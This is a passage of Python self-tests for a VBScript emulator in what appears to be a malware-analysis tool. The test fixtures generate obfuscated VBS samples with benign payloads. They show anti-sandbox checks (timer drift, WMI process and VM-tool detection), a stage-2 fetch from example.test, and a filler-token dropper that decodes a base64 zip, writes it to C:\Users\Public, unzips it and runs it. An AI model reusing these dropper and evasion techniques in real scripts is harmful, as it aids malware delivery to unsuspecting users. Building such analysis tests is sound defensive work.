_VBS_TEST_STAGE2 = ('Set h = CreateObject("MSXML2.XMLHTTP")\nh.Open "GET", "http://example.test/s2.txt", False\n'
                    'WScript.Echo "hello"')


@selftest("vbs emulator: anti-sandbox checks pass (Timer/Sleep, env, WMI process count) + XOR(A-B) drop", "emulators")
def _st_vbs_antisandbox() -> None:
    res = vbs_emulate("a = Timer\nWScript.Sleep 2000\nWScript.Echo Round(Timer - a)")
    assert res["output"] == ["2"], res
    res = vbs_emulate('Set w = GetObject("winmgmts:\\\\.\\root\\cimv2")\n'
                      'WScript.Echo w.ExecQuery("Select * from Win32_Process").Count >= 30, '
                      'w.ExecQuery("Select * from Win32_Process where Name = \'explorer.exe\'").Count, '
                      'w.ExecQuery("Select * from Win32_Process where Name = \'vmtoolsd.exe\'").Count\n'
                      'For Each c In w.ExecQuery("Select * from Win32_ComputerSystem")\n'
                      'WScript.Echo c.Manufacturer, c.NumberOfLogicalProcessors\nNext')
    assert res["output"] == ["True 1 0", "Dell Inc. 8"], res
    code = _vbs_antisandbox_sample(_VBS_TEST_STAGE2)
    res = vbs_emulate(code)
    assert res["error"] is None, res["error"]
    files = {f["path"]: base64.b64decode(f["data_b64"]) for f in res["files"]}
    assert any(p.endswith("stage2.vbs") and d.decode() == _VBS_TEST_STAGE2 for p, d in files.items()), files
    assert any("wscript.exe" in r and "stage2.vbs" in r for r in res["runs"]), res["runs"]
    # the other branch: ExecuteGlobal of the constructed string
    res = vbs_emulate(_vbs_antisandbox_sample(_VBS_TEST_STAGE2, take_drop_path=False))
    assert _VBS_TEST_STAGE2 in res["evals"] and res["output"] == ["hello"], res
    assert "http://example.test/s2.txt" in res["urls"]
    # static fallback solves the same decoder without the interpreter
    assert vbs_static_xor_decode(code) == [_VBS_TEST_STAGE2]
    ctx = AnalysisContext(code.encode(), "as.vbs")
    try:
        layer = ctx.add_layer(code.encode())
        layer.kind, layer.lang = "script", "vbscript"
        kids = _vbs_engine(ctx, layer) or []
        assert any(k.data == _VBS_TEST_STAGE2.encode() for k in kids), kids
        kids = _vbs_static_children(ctx, layer, code, "vbs-emulator") or []
        assert kids and kids[0].data == _VBS_TEST_STAGE2.encode()
    finally:
        ctx.cleanup()


@selftest("vbs emulator: filler-token wrapper, GetRef, XMLDOM bin.base64 -> ADODB.Stream zip -> unzip -> run",
          "emulators")
def _st_vbs_filler_dropper() -> None:
    filler = "/?<=.@,~^>"
    inner = 'WScript.Echo "hello"'
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("hello.vbs", inner)
    b64 = base64.b64encode(buf.getvalue()).decode()
    parts = [b64[i:i + 24] for i in range(0, len(b64), 24)]

    def lit(s: str) -> str:
        mid = len(s) // 2
        return f'Cl("{s[:mid]}{filler}{s[mid:]}")'
    code = ("::::::::::::::::::::::::::::::::\n' junk comment\n" * 50
            + "Function Cl(s)\n  Cl = Replace(s, \"" + filler + "\", \"\")\nEnd Function\n"
            + "Function Junk(a)\n  Junk = (a * 7 + 3) Mod 11\nEnd Function\n"
            + "Sub Go(x, z)\n"
            + f"  Set e = x.createElement({lit('b64')})\n  e.dataType = {lit('bin.base64')}\n"
            + "  e.Text = " + " & ".join(lit(p) if len(p) > 1 else f'"{p}"' for p in parts) + "\n"
            + f"  Set st = CreateObject({lit('ADODB.Stream')})\n"
            + "  st.Type = 1\n  st.Open\n  st.Write e.nodeTypedValue\n"
            + f"  st.SaveToFile {lit('C:\\Users\\Public\\p.zip')}, 2\n  st.Close\n"
            + f"  Set sa = CreateObject({lit('Shell.Application')})\n"
            + '  sa.Namespace("C:\\Users\\Public").CopyHere sa.Namespace("C:\\Users\\Public\\p.zip").Items, 4\n'
            + '  sa.ShellExecute z & "hello.vbs", "", "", "open", 1\nEnd Sub\n'
            + f"Set dom = CreateObject({lit('Microsoft.XMLDOM')})\nq = Junk(5)\n"
            + 'Set g = GetRef("Go")\ng dom, "C:\\Users\\Public\\"\n')
    cleaned, fillers = vbs_strip_filler(code)
    assert fillers == [filler] and cleaned.count(filler) == 1 and '"Microsoft.XMLDOM"' in cleaned, fillers
    t0 = time.monotonic()
    res = vbs_emulate(code)
    assert res["error"] is None and time.monotonic() - t0 < 10, res["error"]
    files = {f["path"].lower(): base64.b64decode(f["data_b64"]) for f in res["files"]}
    assert files.get("c:\\users\\public\\p.zip", b"").startswith(b"PK"), list(files)
    assert files.get("c:\\users\\public\\hello.vbs") == inner.encode(), list(files)
    assert "C:\\Users\\Public\\hello.vbs" in res["runs"], res["runs"]
    res = vbs_emulate('Function F(s)\nF = Replace(s, "' + filler + '", "")\nEnd Function\n'
                      'Set r = GetRef("F")\nWScript.Echo r("a' + filler + 'b")')
    assert res["output"] == ["ab"], res
    # ':' / comment padding is cheap to tokenize
    t0 = time.monotonic()
    pad = (":" * 2000 + "\n" + "' " + "x" * 200 + "\n") * 500
    res = vbs_emulate(pad + 'WScript.Echo "hello"')
    assert res["output"] == ["hello"] and time.monotonic() - t0 < 5, res
